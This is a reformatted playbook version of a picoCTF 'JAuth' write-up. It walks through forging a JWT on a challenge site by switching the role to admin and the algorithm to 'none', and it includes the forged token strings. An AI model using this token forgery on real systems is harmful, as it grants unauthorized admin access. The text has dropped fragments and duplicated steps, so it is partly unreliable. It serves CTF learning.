# JAuth

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2D776116A9EC0060`
> Repository: Cajac/picoCTF-Writeups
> Original path: Challenge_Library_Exclusive/Web_Exploitation/JAuth.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/Challenge_Library_Exclusive/Web_Exploitation/JAuth.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** Unknown
**Difficulty:** medium

## Description

Challenge link: https://learn.cylabacademy.org/library/236

## Concept

Challenge link: https://learn.cylabacademy.org/library/236

## Objective

Reproduce the documented solution for JAuth and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Connect to the website
- Decode the JWT token
- Decode the JWT token (command 2)

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/236

**Expected:** Level: Medium
Points: 300
Tags: Challenge Library Exclusive, Web Exploitation
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: GEOFFREY NJOGU

Description:
Most web application developers use third party components without testing their security. 

Some of the past affected companies are:
 * Equifax (a US credit bureau organization) - breach due to unpatched Apache Struts web framework CVE-2017-5638
 * Mossack Fonesca (Panama Papers law firm) breach - unpatched version of Drupal CMS used
 * VerticalScope (internet media company) - outdated version of vBulletin forum software used

Can you identify the components and exploit the vulnerable one?
The website is running here. Can you become an admin?

You can login as test with the password Test123! to get started.

Hints:
1. Use the web browser tools to check out the JWT cookie.
2. The JWT should always have two (2) . separators.

### analysis: Connect to the website

Browse to the web site and login with test:Test123! Next use your browsers DevTools (press F12) and select the Application tab. Then select the token cookie. Copy the cookie which should look like this This is a Java Web Token (JWT) and it consists of 3 parts separated by dots: Header Payload Signature

**Expected:** eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJhdXRoIjoxNjkwMjIzODc4MjA1LCJhZ2VudCI6Ik1vemlsbGEvNS4wIChXaW5kb3dzIE5UIDEwLjA7IFdpbjY0OyB4NjQpIEFwcGxlV2ViS2l0LzUzNy4zNiAoS0hUTUwsIGxpa2UgR2Vja28pIENocm9tZS8xMTQuMC4wLjAgU2FmYXJpLzUzNy4zNiIsInJvbGUiOiJ1c2VyIiwiaWF0IjoxNjkwMjIzODc4fQ.XbdYap8wn4MDxo8PiK0XYjRv2hE-UHrSa8xlLmTGbEo

### exploitation: Decode the JWT token

Decode the JSON Web Token (JWT) on an online service such as Token.Dev. Replace the dummy/demo JWT with your data. The data is base64-decoded and you can see that the header contains And the payload contains The auth and iat fields are timestamps and will be different in your case. Note that the role field says "user".

Documented artifact:
{
  "typ": "JWT",
  "alg": "HS256"
}

### exploitation: Decode the JWT token (command 2)

Decode the JSON Web Token (JWT) on an online service such as Token.Dev. Replace the dummy/demo JWT with your data. The data is base64-decoded and you can see that the header contains And the payload contains The auth and iat fields are timestamps and will be different in your case. Note that the role field says "user".

Documented artifact:
{
  "auth": 1690223878205,
  "agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{target_ip} Safari/537.36",
  "role": "user",
  "iat": 1690223878
}

### analysis: Create a new JWT token

Instead of role user we want to be admin, so change this field But now we have a problem. The signature isn't valid anymore. However, we can bypass this by changing the algorithm to none. This disables/removes the signature. Copy the new JWT and remember the hint. A JWT should always have two periods and our new JWT only have one. So add an additional period at the end.

Documented artifact:
{
  "auth": 1690223878205,
  "agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{target_ip} Safari/537.36",
  "role": "admin",
  "iat": 1690223878
}

**Expected:** eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0.eyJhdXRoIjoxNjkwMjIzODc4MjA1LCJhZ2VudCI6Ik1vemlsbGEvNS4wIChXaW5kb3dzIE5UIDEwLjA7IFdpbjY0OyB4NjQpIEFwcGxlV2ViS2l0LzUzNy4zNiAoS0hUTUwsIGxpa2UgR2Vja28pIENocm9tZS8xMTQuMC4wLjAgU2FmYXJpLzUzNy4zNiIsInJvbGUiOiJhZG1pbiIsImlhdCI6MTY5MDIyMzg3OH0.

### analysis: Create a new JWT token (command 2)

Instead of role user we want to be admin, so change this field But now we have a problem. The signature isn't valid anymore. However, we can bypass this by changing the algorithm to none. This disables/removes the signature. Copy the new JWT and remember the hint. A JWT should always have two periods and our new JWT only have one. So add an additional period at the end.

Documented artifact:
{
  "typ": "JWT",
  "alg": "none"
}

**Expected:** eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0.eyJhdXRoIjoxNjkwMjIzODc4MjA1LCJhZ2VudCI6Ik1vemlsbGEvNS4wIChXaW5kb3dzIE5UIDEwLjA7IFdpbjY0OyB4NjQpIEFwcGxlV2ViS2l0LzUzNy4zNiAoS0hUTUwsIGxpa2UgR2Vja28pIENocm9tZS8xMTQuMC4wLjAgU2FmYXJpLzUzNy4zNiIsInJvbGUiOiJhZG1pbiIsImlhdCI6MTY5MDIyMzg3OH0.

### flag_recovery: Use the new JWT token to get the flag

Go back to the browser and replace the token cookie with the new one. Then reload the page (press F5). You should now see the following message with the flag. For additional information, please see the references below.

**Expected:** Hello, admin! You have logged in as admin!
<REDACTED_FLAG>

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `Challenge_Library_Exclusive/Web_Exploitation/JAuth.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/Challenge_Library_Exclusive/Web_Exploitation/JAuth.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
